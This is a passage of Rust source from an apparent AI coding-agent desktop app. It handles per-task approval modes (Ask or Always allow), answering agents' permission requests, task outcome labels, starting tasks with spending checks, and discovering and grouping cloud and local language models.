    pub fn label(self) -> &'static str {
        match self {
            Permission::Ask => "Ask",
            Permission::AlwaysAllow => "Always allow",
        }
    }

    /// What the mode does, in one sentence (the switch's hover card).
    pub fn about(self) -> &'static str {
        match self {
            Permission::Ask => "Agents stop and ask before running a command or keeping an edit.",
            Permission::AlwaysAllow => "They don't stop. Everything runs and is kept; you can still Undo.",
        }
    }

    /// The runtime's `approvals.mode` for it.
    fn mode(self) -> &'static str {
        match self {
            Permission::Ask => "write",
            Permission::AlwaysAllow => "yolo",
        }
    }

    /// The permission a config's `approvals.mode` amounts to.
    pub fn of_mode(mode: dove_agent::ApprovalMode) -> Self {
        match mode {
            dove_agent::ApprovalMode::Yolo => Permission::AlwaysAllow,
            dove_agent::ApprovalMode::Write | dove_agent::ApprovalMode::AlwaysAsk => Permission::Ask,
        }
    }

    /// A reopened chat's permission: the one the approval mode it kept
    /// amounts to; Ask for a chat that kept none.
    fn of_kept(kept: Option<&str>) -> Self {
        kept.and_then(dove_agent::ApprovalMode::parse).map_or(Permission::Ask, Permission::of_mode)
    }
}

/// Each task's permission, and what keeps an Always allow task's edits.
#[derive(Default)]
struct Permissions {
    modes: HashMap<EntityId, Permission>,
    keepers: HashMap<EntityId, Subscription>,
    /// The config's `approvals.mode` as a permission: new tasks start on it.
    default: Permission,
    /// Sessions are watched (`init` ran).
    watching: Option<Subscription>,
    /// Reopened chats waiting for their runtime to say which mode they
    /// kept, each with what hears it ([`first_permission`]).
    reopening: HashMap<EntityId, Subscription>,
}

impl Global for Permissions {}

/// `session`'s permission.
pub fn permission(session: &Entity<AgentSession>, cx: &App) -> Permission {
    cx.try_global::<Permissions>()
        .map(|permissions| permissions.modes.get(&session.entity_id()).copied().unwrap_or(permissions.default))
        .unwrap_or_default()
}

/// The permission new tasks start with: the config's approval mode.
pub fn default_permission(cx: &App) -> Permission {
    cx.try_global::<Permissions>().map(|permissions| permissions.default).unwrap_or_default()
}

/// Read the config's approval mode again (Settings changed it).
pub fn reload_default_permission(cx: &mut App) {
    let default = dove_agents::native::agent_dir()
        .map(|dir| Permission::of_mode(dove_agent::load_defaults(&dir).approval))
        .unwrap_or_default();
    cx.default_global::<Permissions>().default = default;
}

/// Watch the project's tasks: each new session runs on the default
/// permission (sent to its runtime), a reopened chat on the one it kept
/// ([`first_permission`]), until its task picks another, and the monthly
/// budget holds them once reached ([`budget`]). Once.
pub fn init(cx: &mut App) {
    budget::init(cx);
    branch::init(cx);
    if cx.try_global::<Permissions>().is_some_and(|permissions| permissions.watching.is_some()) {
        return;
    }
    reload_default_permission(cx);
    crate::ai::init(cx);
    let store = AgentStore::global(cx);
    let watching = cx.observe(&store, |store, cx| {
        let sessions: Vec<Entity<AgentSession>> = store.read(cx).sessions().to_vec();
        let known = cx.default_global::<Permissions>();
        let fresh: Vec<Entity<AgentSession>> =
            sessions.into_iter().filter(|session| !known.modes.contains_key(&session.entity_id())).collect();
        for session in fresh {
            first_permission(&session, cx);
        }
    });
    cx.default_global::<Permissions>().watching = Some(watching);
    let sessions: Vec<Entity<AgentSession>> = store.read(cx).sessions().to_vec();
    for session in sessions {
        first_permission(&session, cx);
    }
}

/// The permission a session dove hasn't seen yet runs on: a new task the
/// config's, sent to its runtime; a saved chat opened again (it has its id
/// from the start) the one it ran on, which its runtime kept, goes on with
/// and reports. Until then (and for a chat that kept none) it shows Ask,
/// and nothing is sent: that would replace the kept mode. A choice made
/// meanwhile ([`set_permission`]) wins.
fn first_permission(session: &Entity<AgentSession>, cx: &mut App) {
    let id = session.entity_id();
    let (reopened, kept) = {
        let session = session.read(cx);
        (session.session_id().is_some(), session.kept_approval_mode().map(|kept| kept.map(str::to_owned)))
    };
    if !reopened {
        let default = default_permission(cx);
        set_permission(session, default, cx);
        return;
    }
    if let Some(kept) = kept {
        set_permission(session, Permission::of_kept(kept.as_deref()), cx);
        return;
    }
    let heard = cx.subscribe(session, |session, event: &AgentSessionEvent, cx| {
        if !matches!(event, AgentSessionEvent::ApprovalModeKept)
            || cx.default_global::<Permissions>().reopening.remove(&session.entity_id()).is_none()
        {
            return;
        }
        let kept = Permission::of_kept(session.read(cx).kept_approval_mode().flatten());
        set_permission(&session, kept, cx);
    });
    let permissions = cx.default_global::<Permissions>();
    permissions.modes.insert(id, Permission::Ask);
    permissions.reopening.insert(id, heard);
}

/// Run `session`'s agents on `permission` from now on: a call waiting on
/// the task runs if `permission` allows it (the runtime judges it again),
/// and the chat keeps it for when it is reopened. Always allow keeps every
/// edit of the task as it lands.
pub fn set_permission(session: &Entity<AgentSession>, permission: Permission, cx: &mut App) {
    let id = session.entity_id();
    let mode: Arc<str> = permission.mode().into();
    session.update(cx, |session, cx| {
        session.command(dove_agents::Command::SetApprovalMode { mode: Some(mode) }, cx);
    });
    let keeper = (permission == Permission::AlwaysAllow).then(|| {
        let set = change_set(session, cx);
        keep_settled(&set, cx);
        cx.observe(&set, |set, cx| keep_settled(&set, cx))
    });
    let permissions = cx.default_global::<Permissions>();
    permissions.modes.insert(id, permission);
    permissions.reopening.remove(&id);
    match keeper {
        Some(keeper) => permissions.keepers.insert(id, keeper),
        None => permissions.keepers.remove(&id),
    };
    cx.refresh_windows();
}

/// Keep the files of `set` no agent is editing now.
fn keep_settled(set: &Entity<ChangeSet>, cx: &mut App) {
    let settled: Vec<_> = set.read(cx).files().iter().filter(|file| file.editing.is_none()).map(|file| file.id).collect();
    for file in settled {
        set.update(cx, |set, cx| set.keep(Some(file), cx)).detach();
    }
}

/// How to answer an agent's request.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Answer {
    Allow,
    /// Allow it and every call of its tool for the rest of the task.
    AlwaysAllow,
    Deny,
}

/// The option of `approval` that gives `answer`: Always allow falls back
/// to allowing once where the request offers no session grant (a
/// dangerous command), Deny to any rejection. Only a permission has them:
/// a guard's Continue or a paused tool's Restart allow too, but are no
/// Allow ([`offers::offers`] gives their answers).
pub fn option_for(approval: &dove_agents::Approval, answer: Answer) -> Option<Arc<str>> {
    use dove_agents::ApprovalKind::*;
    if Waits::of(approval) != Waits::Permission {
        return None;
    }
    let find = |kinds: &[dove_agents::ApprovalKind]| {
        kinds.iter().find_map(|kind| approval.options.iter().find(|option| option.kind == *kind)).map(|option| option.id.clone())
    };
    match answer {
        Answer::Allow => find(&[AllowOnce]),
        Answer::AlwaysAllow => find(&[AllowAlways, AllowOnce]),
        Answer::Deny => find(&[RejectOnce, RejectAlways]),
    }
}

/// Answer `session`'s request `approval` with `answer`; false when it is
/// gone or offers no such answer.
pub fn answer(session: &Entity<AgentSession>, approval: &str, answer: Answer, cx: &mut App) -> bool {
    let option = session
        .read(cx)
        .approvals()
        .find(|pending| &*pending.id == approval)
        .and_then(|pending| option_for(pending, answer).map(|option| (pending.id.clone(), option)));
    let Some((id, option)) = option else { return false };
    session.update(cx, |session, cx| session.respond(id, option, cx));
    true
}

/// A request read for its card: who asks ("Reviewer1"; `None`: the lead),
/// what it wants ("wants to run"), and the command or what it is about.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RequestParts {
    pub agent: Option<String>,
    pub verb: &'static str,
    /// A command, shown as code: the whole of it ([`command_shown`] where
    /// there is no room).
    pub command: Option<String>,
    /// What else it names ("3 old files in crates/dove/src/settings_v1/").
    pub subject: Option<String>,
}

/// Read an approval's title (`[Reviewer1] $ cargo test`, `Edit src/a.rs`,
/// the runtime's `edit: src/a.rs +2 more`) and detail.
pub fn request_parts(title: &str, detail: Option<&str>) -> RequestParts {
    let (agent, title) = match title.strip_prefix('[').and_then(|rest| rest.split_once("] ")) {
        Some((agent, title)) => (Some(agent.to_string()), title.trim()),
        None => (None, title.trim()),
    };
    if let Some(first) = title.strip_prefix("$ ") {
        // The detail is the whole command, after the reason a safety check
        // gave when one made it ask.
        let command = detail.and_then(|detail| detail.find(first.trim()).map(|at| detail[at..].trim())).filter(|command| !command.is_empty()).unwrap_or(first);
        return RequestParts { agent, verb: "wants to run", command: Some(command.to_owned()), subject: None };
    }
    // A change to files: its call's arguments say which and how.
    if let Some((verb, subject)) = detail.and_then(file_request) {
        let verb = match verb {
            "delete" => "wants to delete",
            "move" => "wants to move",
            _ => "wants to edit",
        };
        return RequestParts { agent, verb, command: None, subject: Some(subject) };
    }
    let (head, rest) = title.split_once(' ').unwrap_or((title, ""));
    let verb = match head.trim_end_matches(':').to_ascii_lowercase().as_str() {
        "edit" | "write" | "patch" => "wants to edit",
        "delete" | "remove" => "wants to delete",
        "move" | "rename" => "wants to move",
        "fetch" | "open" => "wants to open",
        _ => "asks",
    };
    let subject = if verb == "asks" { title } else { rest.trim() };
    RequestParts { agent, verb, command: None, subject: (!subject.is_empty()).then(|| subject.to_string()) }
}

/// A command as a row shows it: whole when it is one line, else its first
/// line and how many more there are ("+3 more lines"); a row of one offers
/// Open, not Allow, so it is answered where it shows whole
/// ([`offers::offers`]).
pub fn command_shown(command: &str) -> String {
    let mut lines = command.trim().lines();
    let first = lines.next().unwrap_or_default().trim_end();
    match lines.count() {
        0 => first.to_owned(),
        1 => format!("{first}  +1 more line"),
        more => format!("{first}  +{more} more lines"),
    }
}

/// The longest command a one-line place (Ctrl K's rows, the agents popup,
/// a notice) names whole, and so offers Allow beside.
const LINE_COMMAND: usize = 32;

/// Whether a one-line place names all `request` asks to run: no command,
/// or one of one line at most [`LINE_COMMAND`] long. A place that names
/// less offers no Allow; the task shows the whole command.
pub fn fits_a_line(request: &Request) -> bool {
    request_parts(&request.title, request.detail.as_deref()).command.is_none_or(|command| !command.contains('\n') && command.chars().count() <= LINE_COMMAND)
}

/// What a request to change files does, from its call's arguments
/// (`detail`, as JSON): "delete", "move" or "edit", and what it touches:
/// the file, or "3 files in crates/dove/src/settings_v1/". `None` when the
/// request names no files (a command).
pub fn file_request(detail: &str) -> Option<(&'static str, String)> {
    let json: serde_json::Value = serde_json::from_str(detail).ok()?;
    let entries: Vec<&serde_json::Value> = match json.get("files").and_then(serde_json::Value::as_array) {
        Some(files) => files.iter().collect(),
        None => vec![&json],
    };
    let mut paths = Vec::new();
    let mut verb = None;
    for entry in entries {
        paths.push(entry.get("path")?.as_str()?.replace('\\', "/"));
        // `op` deletes or moves the file itself only for a `file` change
        // (a block's `delete` edits the file).
        let whole = entry.get("kind").and_then(serde_json::Value::as_str).map_or(entry.get("symbol").is_none(), |kind| kind == "file");
        let this = match entry.get("op").and_then(serde_json::Value::as_str) {
            Some("delete") if whole => "delete",
            Some("move") if whole => "move",
            _ => "edit",
        };
        verb = match verb {
            None => Some(this),
            Some(verb) if verb == this => Some(verb),
            Some(_) => Some("edit"),
        };
    }
    // No files (`{"files": []}`): not a file request.
    let verb = verb?;
    let subject = match paths.as_slice() {
        [one] => one.clone(),
        all => {
            // The folder they all are in, when they share one.
            let dirs: Vec<Vec<&str>> = all.iter().map(|path| path.split('/').collect::<Vec<_>>()).map(|mut parts| { parts.pop(); parts }).collect();
            let common = dirs[0].iter().enumerate().take_while(|(ix, part)| dirs.iter().all(|dir| dir.get(*ix) == Some(part))).count();
            match common {
                0 => format!("{} files", all.len()),
                _ => format!("{} files in {}/", all.len(), dirs[0][..common].join("/")),
            }
        }
    };
    Some((verb, subject))
}

/// How long a task ran and what it cost, as a plan card's corner says it:
/// "6m · $0.41".
pub fn spent(elapsed: Duration, cost: Option<f64>) -> String {
    let time = age(elapsed, false);
    let time = if time == "now" { "<1m".to_string() } else { time };
    match cost {
        Some(cost) => format!("{time} · ${cost:.2}"),
        None => time,
    }
}

/// Files a task leaves to review: those its change set still holds (`set`,
/// once something made it; before that every one of its `files`), and
/// those its commits on a branch of its own (`on_branch`, not merged yet)
/// changed: that work is in no project folder until merged.
fn pending_files(set: Option<usize>, files: usize, on_branch: Option<&crate::shell::branches::TaskBranch>) -> usize {
    set.unwrap_or(files) + on_branch.map_or(0, |branch| branch.files)
}

/// The files a task came to: its branch's (`branch`, once it changed any),
/// else the more of its last run's measured change (`run`: the whole run,
/// across resumes, workers' merged edits included) and its lead's own
/// edits (`lead`: its transcript's, every turn; workers' aren't in it).
fn outcome_files(lead: usize, run: Option<usize>, branch: Option<usize>) -> usize {
    branch.filter(|files| *files > 0).unwrap_or_else(|| run.map_or(lead, |run| run.max(lead)))
}

/// A task that would be done while its branch isn't read yet (`unread`)
/// stays in Working: it may have work there to review, and moving to Done
/// first would keep its Ready to review from being announced.
fn until_read(column: Column, unread: bool) -> Column {
    if column == Column::Done && unread { Column::Working } else { column }
}

/// What became of a finished task, as its row says: "Kept · 4 files",
/// "Merged · 6 files", "On its branch · 2 files", "Answered", "Stopped".
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Outcome {
    /// Its changes were kept.
    Kept { files: usize },
    /// Workers' held changes, or its branch, were merged into the project.
    Merged { files: usize },
    /// Its changes were undone.
    Undone { files: usize },
    /// Its work is still only on its own branch, merged nowhere.
    OnBranch { files: usize },
    /// A question answered with no agents and no edits.
    Answered,
    /// It ran to its end with nothing to keep.
    Done,
    /// It was stopped before its end, with `files` changed: Resume goes on.
    Stopped { files: usize },
}

impl Outcome {
    /// The outcome of a task that is an `answer`, changed `files`, had held
    /// changes or its branch `merged`, was `undone` as one step, and has
    /// work left `on_branch` only.
    pub fn of(answer: bool, files: usize, merged: bool, undone: bool, on_branch: bool) -> Self {
        if undone && files > 0 {
            Outcome::Undone { files }
        } else if answer {
            Outcome::Answered
        } else if merged && files > 0 {
            Outcome::Merged { files }
        } else if on_branch && files > 0 {
            Outcome::OnBranch { files }
        } else if files > 0 {
            Outcome::Kept { files }
        } else {
            Outcome::Done
        }
    }

    pub fn label(self) -> String {
        let (word, files) = match self {
            Outcome::Kept { files } => ("Kept", files),
            Outcome::Merged { files } => ("Merged", files),
            Outcome::Undone { files } => ("Undone", files),
            Outcome::OnBranch { files } => ("On its branch", files),
            Outcome::Answered => return "Answered".into(),
            Outcome::Done => return "Done".into(),
            Outcome::Stopped { files: 0 } => return "Stopped".into(),
            Outcome::Stopped { files } => ("Stopped", files),
        };
        if files == 1 { format!("{word} · 1 file") } else { format!("{word} · {files} files") }
    }
}

/// Whether a task whose lead is in `status` was stopped: its latest run
/// ended `outcome` Stopped, and nothing of it runs or waits for Resume.
pub fn stopped(status: &Status, outcome: Option<&RunOutcome>) -> bool {
    !crate::agents::is_running(status) && *status != Status::Interrupted && outcome == Some(&RunOutcome::Stopped)
}

/// [`stopped`] for `session`'s task.
pub fn was_stopped(session: &AgentSession) -> bool {
    let outcome = session.flow().and_then(|flow| flow.run.as_ref()).and_then(|run| run.finished.as_ref()).map(|finished| &finished.outcome);
    stopped(session.status(), outcome)
}

/// What Resume and Continue tell a stopped task.
pub const GO_ON: &str = "Go on where you left off.";

/// Whether `task` matches a search: every word of `query` in its title,
/// its agents' lines, its chat or the names of the files it changed,
/// ignoring case.
pub fn matches(task: &TaskSummary, query: &str, cx: &App) -> bool {
    if query.trim().is_empty() {
        return true;
    }
    let session = task.session.read(cx);
    let lines = std::iter::once(task.title.to_string())
        .chain(task.agents.iter().map(|agent| format!("{} {}", agent.role.label(), agent.activity)))
        .chain(session.items().iter().filter_map(|item| match item {
            Item::User { text, .. } | Item::Assistant { text, .. } => Some(text.clone()),
            _ => None,
        }))
        .chain(session.work().files().iter().map(|file| file.path.to_string_lossy().into_owned()));
    matches_words(lines, query)
}

fn matches_words(lines: impl Iterator<Item = String>, query: &str) -> bool {
    let haystack = lines.map(|line| line.to_lowercase()).collect::<Vec<_>>().join("\n");
    query.split_whitespace().all(|word| haystack.contains(&word.to_lowercase()))
}

/// What a new task starts with.
#[derive(Clone, Debug, Default)]
pub struct StartOptions {
    pub permission: Permission,
    /// `provider/id`; `None` runs the configured model.
    pub model: Option<Arc<str>>,
}

/// Start a task in the project `window` shows (a window behind another
/// starts in its own, not in the front one's): a new session given
/// `prompt`, on `options`' permission and model. `None` (with a notice
/// saying why) when no agent can start yet.
pub fn start(
    prompt: String,
    attachments: Vec<dove_agents::Attachment>,
    options: StartOptions,
    window: &mut Window,
    cx: &mut App,
) -> Option<Entity<AgentSession>> {
    let root = window_root(window, cx)?;
    start_in(root, prompt, attachments, options, window, cx)
}

/// [`start`] on the flow `flow` rather than the one the project resolves
/// to (the new-task box's "+" › Flow); `None` is [`start`].
pub fn start_on_flow(
    prompt: String,
    attachments: Vec<dove_agents::Attachment>,
    options: StartOptions,
    flow: Option<dove_agents::FlowChoice>,
    window: &mut Window,
    cx: &mut App,
) -> Option<Entity<AgentSession>> {
    let root = window_root(window, cx)?;
    start_with(root, prompt, attachments, options, flow, window, cx)
}

/// The folder of the project `window` shows; the front project's in a
/// window that is no project window (a pop-out).
fn window_root(window: &Window, cx: &App) -> Option<std::path::PathBuf> {
    crate::projects::window_root(window, cx).or_else(|| front_root(cx))
}

/// [`start`] in the folder `root`: a worktree of the project on the
/// task's own branch (Ctrl K's "on new branch").
pub fn start_in(
    root: std::path::PathBuf,
    prompt: String,
    attachments: Vec<dove_agents::Attachment>,
    options: StartOptions,
    window: &mut Window,
    cx: &mut App,
) -> Option<Entity<AgentSession>> {
    start_with(root, prompt, attachments, options, None, window, cx)
}

/// [`start_in`] on `flow`, else on the project's flow.
fn start_with(
    root: std::path::PathBuf,
    prompt: String,
    attachments: Vec<dove_agents::Attachment>,
    options: StartOptions,
    flow: Option<dove_agents::FlowChoice>,
    window: &mut Window,
    cx: &mut App,
) -> Option<Entity<AgentSession>> {
    let store = AgentStore::global(cx);
    let Some(info) = store.read(cx).startable().cloned() else {
        let text = if store.read(cx).flock().is_none() {
            "The agents are still loading; try again in a moment"
        } else {
            "No model is connected yet: sign in or add an API key in Settings › Models"
        };
        crate::workspace::notify(window, cx, crate::project::NoticeLevel::Info, text);
        return None;
    };
    init(cx);
    // A flow someone else made asks once before it first runs (crate::pages::flows::first_run).
    let first_run = crate::pages::flows::first_run::of_task(flow.as_ref(), &root, cx);
    let session = store.update(cx, |store, cx| match flow {
        Some(flow) => store.start_with_flow(&info, root, flow, cx),
        None => store.start(&info, root, cx),
    });
    // Another task changes this working tree: say so as this one starts
    // (its card says it too while both work).
    if let Some(other) = other_at_work_in(&session, cx) {
        crate::workspace::notify(window, cx, crate::project::NoticeLevel::Info, shared_folder_note(&other));
    }
    set_permission(&session, options.permission, cx);
    if let Some(model) = options.model {
        session.update(cx, |session, cx| session.set_model(model, cx));
    }
    if let Some((asked, at)) = first_run {
        let (waiting, closing) = (session.clone(), session.clone());
        // Deferred: "Run it" is clicked inside the window's update, and the
        // spending question needs that window.
        let run = Box::new(move |cx: &mut App| {
            cx.defer(move |cx| {
                let folder = waiting.read(cx).cwd().to_path_buf();
                let spend_asks = cx
                    .active_window()
                    .and_then(|handle| handle.update(cx, |_, window, cx| crate::spending::estimate::ask_first(&waiting, &prompt, &attachments, &folder, window, cx)).ok())
                    .unwrap_or(false);
                if !spend_asks {
                    crate::ai::queue::prompt_or_wait(&waiting, prompt, attachments, cx);
                }
            })
        });
        let cancel: Box<dyn FnOnce(&mut App)> = Box::new(move |cx: &mut App| AgentStore::global(cx).update(cx, |store, cx| store.close(&closing, cx)));
        crate::pages::flows::first_run::ask(asked, at, run, Some(cancel), cx);
        return Some(session);
    }
    // Settings › Spending: a task like earlier ones that cost more than
    // the per-task limit asks first (crate::spending::estimate).
    let folder = session.read(cx).cwd().to_path_buf();
    if crate::spending::estimate::ask_first(&session, &prompt, &attachments, &folder, window, cx) {
        return Some(session);
    }
    // Settings › Agents › Tasks at once: past it, the task waits in Working.
    crate::ai::queue::prompt_or_wait(&session, prompt, attachments, cx);
    Some(session)
}

/// A model a task can run on, as the model picker lists it.
#[derive(Clone, Debug, PartialEq)]
pub struct ModelChoice {
    /// `provider/id`.
    pub id: Arc<str>,
    pub name: SharedString,
    pub provider: Arc<str>,
    /// What it is good at, or how it is reached ("hard problems", "via API
    /// key", "Ollama · free").
    pub note: SharedString,
    /// The picker's group ("Anthropic", "On this machine").
    pub group: SharedString,
    /// USD per million input tokens; None on this machine (free).
    pub price: Option<f64>,
    /// The context window, in tokens.
    pub context: u32,
    /// It reads images.
    pub images: bool,
}

/// The models with a credential (or local), and the lead's configured one.
#[derive(Default)]
struct Models {
    choices: Vec<ModelChoice>,
    /// The catalog's models of providers with no credential yet (a model
    /// picker's search offers them with Connect).
    unconnected: Vec<ModelChoice>,
    /// Providers whose only credential is a key in the environment: they
    /// show once connected (Settings › AI and models).
    env_only: Vec<Arc<str>>,
    default: Option<Arc<str>>,
    /// Read at least once.
    loaded: bool,
    /// A model is connected: a sign-in or key, or a lead model the user
    /// picked. A local server's models are found without either, so
    /// they alone don't count until one is picked ("Use").
    connected: bool,
    /// When none is, a model server found on this machine.
    local: Option<LocalModel>,
    loading: Option<Task<()>>,
}

impl Global for Models {}

/// A model on a server running on this machine (Ollama, LM Studio,
/// llama.cpp) that no role uses yet ("On this computer · Ollama found ·
/// llama 3.3 70B").
#[derive(Clone, Debug, PartialEq)]
pub struct LocalModel {
    /// `provider/id`.
    pub id: Arc<str>,
    /// "Ollama found · llama 3.3 70B".
    pub found: SharedString,
}

/// The catalog's models of providers with no credential yet (what a
/// shared flow may name that can't run here until its provider is
/// connected).
pub fn unconnected_models(cx: &App) -> Vec<ModelChoice> {
    cx.try_global::<Models>().map(|models| models.unconnected.clone()).unwrap_or_default()
}

/// Every model a task can run on, grouped by provider (loaded in the
/// background; empty until [`load_models`] finished).
pub fn model_choices(cx: &App) -> Vec<ModelChoice> {
    cx.try_global::<Models>().map(|models| models.choices.clone()).unwrap_or_default()
}

/// The model new tasks run on unless picked: the lead role's.
pub fn default_model(cx: &App) -> Option<Arc<str>> {
    cx.try_global::<Models>().and_then(|models| models.default.clone())
}

/// No model is connected: the models were read and nothing can run a task
/// (no sign-in, no key, no local model in use). `Some` holds a local model
/// server's model that could, when one runs.
pub fn no_model(cx: &App) -> Option<Option<LocalModel>> {
    let models = cx.try_global::<Models>()?;
    (models.loaded && !models.connected).then(|| models.local.clone())
}

/// Run tasks on `model` (`provider/id`, a local server's model): the lead
/// role uses it, and the agents it starts inherit it.
pub fn use_model(model: Arc<str>, cx: &mut App) {
    let saved = cx.background_executor().spawn(async move {
        let dir = dove_agents::native::agent_dir().ok_or_else(|| anyhow::anyhow!("no agent folder"))?;
        dove_agent::save_role(&dir, "lead", Some(&model))
    });
    cx.spawn(async move |cx| {
        if let Err(error) = saved.await {
            log::warn!("using the local model failed: {error:#}");
        }
        cx.update(load_models);
    })
    .detach();
}

/// Read the models again (at start, and when sign-ins change).
pub fn load_models(cx: &mut App) {
    let work = cx.background_executor().spawn(async {
        let catalog = dove_agents::native::catalog().ok();
        let auth = dove_agents::native::auth().ok();
        let (available, unconnected, env_only) = match (catalog, auth) {
            (Some(catalog), Some(auth)) => {
                use dove_llm::CredentialSource as _;
                let available = catalog.available(&*auth);
                let unconnected: Vec<dove_llm::Model> =
                    catalog.all().iter().filter(|model| !auth.has_credential(&model.provider)).cloned().collect();
                let stored: Vec<String> = auth.stored().unwrap_or_default().into_iter().map(|(id, _)| id).collect();
                let specs = dove_llm::catalog::spec::providers();
                let mut env_only: Vec<Arc<str>> = Vec::new();
                for model in &available {
                    let from_env = specs.get(&model.provider).is_some_and(|spec| {
                        !spec.allows_missing_api_key
                            && spec.env.iter().any(|name| std::env::var(name).is_ok_and(|value| !value.trim().is_empty()))
                    });
                    if from_env && !stored.iter().any(|id| **id == *model.provider) && !env_only.contains(&model.provider) {
                        env_only.push(model.provider.clone());
                    }
                }
                (available, unconnected, env_only)
            }
            _ => (Vec::new(), Vec::new(), Vec::new()),
        };
        let roles = dove_agents::native::roles().unwrap_or_default();
        // A provider whose key is only in the environment that a role runs
        // on, or a model was picked of, is in use: it stays in the pickers.
        let recent = crate::settings::Settings::load().recent_models;
        let used: Vec<&str> = roles
            .iter()
            .filter_map(|role| role.model.as_ref().map(|model| &*model.provider))
            .chain(recent.iter().filter_map(|id| id.split_once('/').map(|(provider, _)| provider)))
            .collect();
        let env_in_use = in_use(&env_only, &used);
        let lead = roles.into_iter().find(|role| role.role == "lead");
        let picked = lead.as_ref().is_some_and(|lead| lead.configured.is_some());
        let default = lead.and_then(|lead| lead.model).map(|model| Arc::<str>::from(format!("{}/{}", model.provider, model.id)));
        let choice = |model: &dove_llm::Model| ModelChoice {
            id: format!("{}/{}", model.provider, model.id).into(),
            name: SharedString::from(model.name.to_string()),
            provider: model.provider.clone(),
            note: model_note(&model.provider, &model.id, &model.base_url).into(),
            group: provider_group(&model.provider, &model.base_url).into(),
            price: (!is_local(&model.provider, &model.base_url)).then_some(model.pricing.input),
            context: model.context_window,
            images: model.images,
        };
        let choices = available.iter().map(choice).collect::<Vec<_>>();
        let unconnected = unconnected.iter().map(choice).collect::<Vec<_>>();
        // Found models of a local server are available unasked: connected
        // is a cloud model or a picked lead.
        let connected = picked || available.iter().any(|model| !is_local(&model.provider, &model.base_url));
        // Nothing to run on: look for a model server on this machine.
        let local = (!connected).then(local_model).flatten();
        (choices, unconnected, env_only, env_in_use, default, connected, local)
    });
    let task = cx.spawn(async move |cx| {
        let (choices, unconnected, env_only, env_in_use, default, connected, local) = work.await;
        cx.update(|cx| {
            let models = cx.default_global::<Models>();
            models.choices = choices;
            models.unconnected = unconnected;
            models.env_only = env_only;
            models.default = default;
            models.connected = connected;
            models.local = local;
            models.loaded = true;
            models.loading = None;
            crate::ai::providers::keep_env_in_use(&env_in_use, cx);
            cx.refresh_windows();
        });
    });
    cx.default_global::<Models>().loading = Some(task);
}

/// Of `env_only` (providers whose key is only in the environment), those
/// `used` names.
fn in_use(env_only: &[Arc<str>], used: &[&str]) -> Vec<Arc<str>> {
    env_only.iter().filter(|provider| used.contains(&&***provider)).cloned().collect()
}

/// Providers whose only credential is a key found in the environment.
pub fn env_only_providers(cx: &App) -> Vec<Arc<str>> {
    cx.try_global::<Models>().map(|models| models.env_only.clone()).unwrap_or_default()
}

/// The first model of the first model server running on this machine
/// (probes localhost: run off the UI thread).
fn local_model() -> Option<LocalModel> {
    use dove_llm::catalog::{
        discovery::{self, Kind},
        models_yml::ModelsConfig,
    };
    let env = |name: &str| std::env::var(name).ok().filter(|value| !value.trim().is_empty());
    let (config, _) = ModelsConfig::load(&dove_agents::native::agent_dir()?);
    discovery::servers(&config, &env).iter().find_map(|server| {
        let kind = match server.kind {
            Kind::Ollama => "Ollama",
            Kind::LmStudio => "LM Studio",
            Kind::LlamaCpp => "llama.cpp",
            _ => return None,
        };
        let model = discovery::discover(server, &env).ok()?.into_iter().next()?;
        Some(LocalModel { id: format!("{}/{}", model.provider, model.id).into(), found: format!("{kind} found · {}", local_name(&model.id)).into() })
    })
}

/// A local model's id as people write it: "llama3.3:70b" → "llama 3.3 70B".
fn local_name(id: &str) -> String {
    let (base, tag) = id.split_once(':').unwrap_or((id, ""));
    let mut name = String::new();
    let mut letters = false;
    for c in base.chars() {
        if c.is_ascii_digit() && letters {
            name.push(' ');
        }
        letters = c.is_alphabetic();
        name.push(c);
    }
    match tag.strip_suffix('b').filter(|size| !size.is_empty() && size.chars().all(|c| c.is_ascii_digit() || c == '.')) {
        Some(size) => format!("{name} {size}B"),
        None if tag.is_empty() || tag == "latest" => name,
        None => format!("{name} {tag}"),
    }
}

/// Whether a provider runs on this machine.
fn is_local(provider: &str, base_url: &str) -> bool {
    matches!(provider, "ollama" | "lmstudio" | "llamacpp")
        || base_url.contains("://localhost")
        || base_url.contains("://127.0.0.1")
}

/// The picker's group for a provider.
fn provider_group(provider: &str, base_url: &str) -> String {
    if is_local(provider, base_url) {
        return "On this machine".into();
    }
    match provider {
        "anthropic" | "anthropic-api" => "Anthropic".into(),
        "openai" | "openai-codex" | "openai-codex-device" => "OpenAI".into(),
        "google" | "google-gemini-cli" | "google-antigravity" | "google-vertex" => "Google".into(),
        "openrouter" => "OpenRouter".into(),
        other => {
            let mut name = other.to_string();
            if let Some(first) = name.get_mut(..1) {
                first.make_ascii_uppercase();
            }
            name
        }
    }
}

/// What a model is good at, by its family, or how it is reached.
fn model_note(provider: &str, id: &str, base_url: &str) -> String {
    if is_local(provider, base_url) {
        let host = if provider == "ollama" { "Ollama" } else { "local" };
        return format!("{host} · free");
    }
    let id = id.to_ascii_lowercase();
    if id.contains("opus") {
        "hard problems".into()
    } else if id.contains("sonnet") {
        "everyday work".into()
    } else if id.contains("haiku") || id.contains("mini") || id.contains("flash") {
        "quick questions".into()
    } else if provider.ends_with("-api") || matches!(provider, "openai" | "openrouter" | "google") {
        "via API key".into()
    } else {
        String::new()
    }
}

/// `session`'s change set: every edit of the task, by everyone, followed
/// live. One per task (the Changes view's), so Keep and Undo anywhere show
/// everywhere.
pub fn change_set(session: &Entity<AgentSession>, cx: &mut App) -> Entity<ChangeSet> {
    crate::changes::sessions::of_session(session, cx)
}

/// The role of the agent `name` names in `session`'s change set: a
/// subagent's by its kind; the lead's own edits are a Worker's.
pub fn role_of(session: &AgentSession, name: &str) -> Role {
    session
        .subagents()
        .iter()
        .find(|agent| &*agent.id == name)
        .map_or(Role::Worker, |agent| Role::of_agent(agent.agent.as_deref().unwrap_or("worker")))
}

/// What the task's own agent is called where its work shows (its edits in
/// the file tree, in Review).
pub const LEAD_NAME: &str = "AI";

/// What the UI calls the agent `name` names in `session` (a change set's
/// or a plan's name for it): a subagent by the name its lead gave it
/// ("Parser"), the task's own agent [`LEAD_NAME`].
pub fn agent_name(session: &AgentSession, name: &str) -> SharedString {
    find_agent(session.subagents(), name).map_or(SharedString::new_static(LEAD_NAME), |agent| SharedString::from(agent.name.clone()))
}

/// Lines `agent` changed in `set` that nobody kept or undone yet (added and
/// removed), over the files measured so far: the plan's "4 lines to keep".
pub fn lines_to_keep(set: &ChangeSet, agent: &str) -> usize {
